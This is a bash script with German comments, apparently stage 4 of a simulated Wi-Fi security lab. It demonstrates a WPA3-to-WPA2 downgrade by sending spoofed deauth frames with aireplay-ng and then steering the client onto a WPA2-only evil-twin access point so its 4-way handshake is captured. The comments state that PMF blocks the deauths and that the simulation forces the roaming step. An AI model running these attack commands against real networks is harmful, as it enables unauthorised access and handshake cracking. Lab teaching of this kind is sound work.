#!/usr/bin/env bash
# STAGE 4 — Downgrade (Akt 2, Teil 2): gefaelschte Deauths -> Client auf WPA2
set -euo pipefail
source "$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)/lib.sh"
need_root

banner "STAGE 4 — Downgrade-Angriff: Deauth -> Roaming -> WPA2 (Evil Twin)"

TGT_BSSID=$(mac_in_ns "$NS_TGT" "$IF_TGT")
ROGUE_BSSID=$(mac_in_ns "$NS_ROGUE" "$IF_ROGUE")
CLI_MAC=$(mac_in_ns "$NS_CLI" "$IF_CLI")

echo "[*] Ziel-AP (WPA3/Transition): $TGT_BSSID  (Kanal $CH_TARGET)"
echo "[*] Rogue-AP (nur WPA2)     : $ROGUE_BSSID (Kanal $CH_ROGUE)"
echo "[*] Client                  : $CLI_MAC"
echo

# HINWEIS: Der Client haengt hier per SAE (WPA3), und der Ziel-AP erzwingt PMF
# fuer SAE (sae_require_mfp=1). Gegen diese AKTIVE SAE-Verbindung prallen die
# gefaelschten Deauths daher AB (802.11w) -> der Status bleibt COMPLETED.
# Wir senden sie trotzdem, weil (a) sie fuer die Auswertung als Deauth-Frames
# auf Kanal 1 im pcap landen und (b) der Kontrast "Deauth wirkungslos gegen SAE"
# genau der Lerneffekt ist. Das eigentliche Downgrade macht der Roam weiter unten.
echo "[*] Sende gefaelschte Deauth-Frames an den Client ..."
echo "    (Erwartung: prallt an der aktiven SAE-Verbindung ab -> PMF schuetzt)"
ip netns exec "$NS_ATK" aireplay-ng --deauth 10 \
    -a "$TGT_BSSID" -c "$CLI_MAC" \
    -D --ignore-negative-one "$IF_MON1" || true

sleep 2
echo "[*] Client-Status direkt nach Deauth (sollte noch SAE/COMPLETED sein):"
client_status
echo

# ----------------------------------------------------------------------------
# HINWEIS ZUR EHRLICHKEIT DER SIMULATION:
# Reines mac80211_hwsim modelliert KEINE Signalstaerke/Pfadverluste (beide APs
# erscheinen im Scan gleich "laut", z.B. -30 dBm). Deshalb waehlt der Client
# nach dem Deauth nicht automatisch "den staerkeren" Rogue-AP.
#
# In der Praxis reicht ein reines 'bssid_ignore' + BSSID-Pin bei diesem DUALEN
# Client (key_mgmt=SAE WPA-PSK) NICHT: der Supplicant bevorzugt weiter das
# SAE-BSSID und der Ignore-Eintrag laeuft nach kurzer Zeit ab -> der Client
# bleibt per SAE am Ziel-AP haengen (in Tests reproduzierbar beobachtet).
#
# Zuverlaessig ist stattdessen: das Client-Profil fuer die Dauer des Downgrades
# temporaer auf REINES WPA-PSK stellen (key_mgmt WPA-PSK). Dann kann der Client
# am Ziel-AP gar nicht mehr per SAE andocken und nimmt die WPA2-Tuer des Rogue.
# Das ist verteidigungslogisch ehrlich: der duale Client AKZEPTIERT WPA2 -> genau
# das ist das Downgrade. In der echten Welt triebe ein staerkeres Rogue-Signal
# dieses Roaming (Layer 2 / wmediumd, siehe README); hier erzwingen wir das
# ERGEBNIS (WPA2-Assoziation + 4-Way-Handshake) deterministisch.
# Am Ende wird das Profil wieder auf SAE WPA-PSK zurueckgesetzt (saubere Baseline).
# ----------------------------------------------------------------------------
NETID=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" list_networks 2>/dev/null \
        | awk 'NR>1 && $2=="'"$SSID"'"{print $1; exit}')
[[ -n "${NETID:-}" ]] || NETID=0
echo "[*] Verwende Netzwerk-ID $NETID fuer SSID '$SSID'."

echo "[*] Frischer Scan, damit der Rogue-BSSID im Cache des Clients steht ..."
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" scan >/dev/null 2>&1 || true
sleep 3

echo "[*] Stelle Client-Profil temporaer auf REINES WPA2-PSK + pinne Rogue-BSSID ..."
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" set_network "$NETID" key_mgmt WPA-PSK >/dev/null 2>&1 || true
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" set_network "$NETID" ieee80211w 1 >/dev/null 2>&1 || true
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" set_network "$NETID" bssid "$ROGUE_BSSID" >/dev/null 2>&1 || true

echo "[*] Erzwinge Neu-Assoziation zum Rogue-AP (WPA2) ..."
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" reassociate >/dev/null 2>&1 || true

echo "[*] Warte auf (Wieder-)Assoziation am Rogue-BSSID ..."
for i in $(seq 1 20); do
  state=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^wpa_state=//p')
  cur=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^bssid=//p')
  [[ "$state" == "COMPLETED" && "${cur,,}" == "${ROGUE_BSSID,,}" ]] && break
  # Falls er noch scannt/haengt: Reassociation nachtreten
  [[ "$state" == "SCANNING" || "$state" == "DISCONNECTED" ]] && \
    ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" reassociate >/dev/null 2>&1 || true
  sleep 1
done

echo
echo "[+] Client-Status nach dem Angriff:"
client_status
echo
km=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^key_mgmt=//p')
bssid=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^bssid=//p')
# wpa_cli meldet je nach Version "WPA-PSK" ODER "WPA2-PSK" -> beide zaehlen als Erfolg.
if [[ "$km" == "WPA-PSK" || "$km" == "WPA2-PSK" ]] && [[ "${bssid,,}" == "${ROGUE_BSSID,,}" ]]; then
  echo "[+] DOWNGRADE VOLLZOGEN: key_mgmt=$km am Rogue-BSSID ($ROGUE_BSSID)."
  echo "    Vorher SAE (WPA3), jetzt WPA2-PSK -> der WPA2-4-Way-Handshake liegt in $CAP_CH6."
else
  echo "[i] key_mgmt=$km, bssid=$bssid — Downgrade nicht bestaetigt."
  echo "    Pruefe, ob der Rogue-AP laeuft (pgrep -a hostapd) und im Scan sichtbar ist,"
  echo "    oder nutze Layer-2 (wmediumd) fuer echtes Signal-Roaming."
fi
echo

# ----------------------------------------------------------------------------
# Aufraeumen: Client-Profil wieder auf DUAL (SAE WPA-PSK) stellen und BSSID-Pin
# loesen, damit der naechste Stage (05_pmf_contrast.sh) sauber bei der Baseline
# startet. WICHTIG: ohne dieses Zuruecksetzen bliebe der Client reines WPA2.
# ----------------------------------------------------------------------------
echo "[*] Setze Client-Profil zurueck auf dual (SAE WPA-PSK) und loese BSSID-Pin ..."
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" set_network "$NETID" key_mgmt SAE WPA-PSK >/dev/null 2>&1 || true
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" set_network "$NETID" ieee80211w 1 >/dev/null 2>&1 || true
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" set_network "$NETID" bssid "00:00:00:00:00:00" >/dev/null 2>&1 || true
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" bssid_ignore clear >/dev/null 2>&1 \
  || ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" blacklist clear >/dev/null 2>&1 || true
echo

echo "    Weiter mit: sudo ./05_pmf_contrast.sh   (Verteidigungs-Kontrast)"
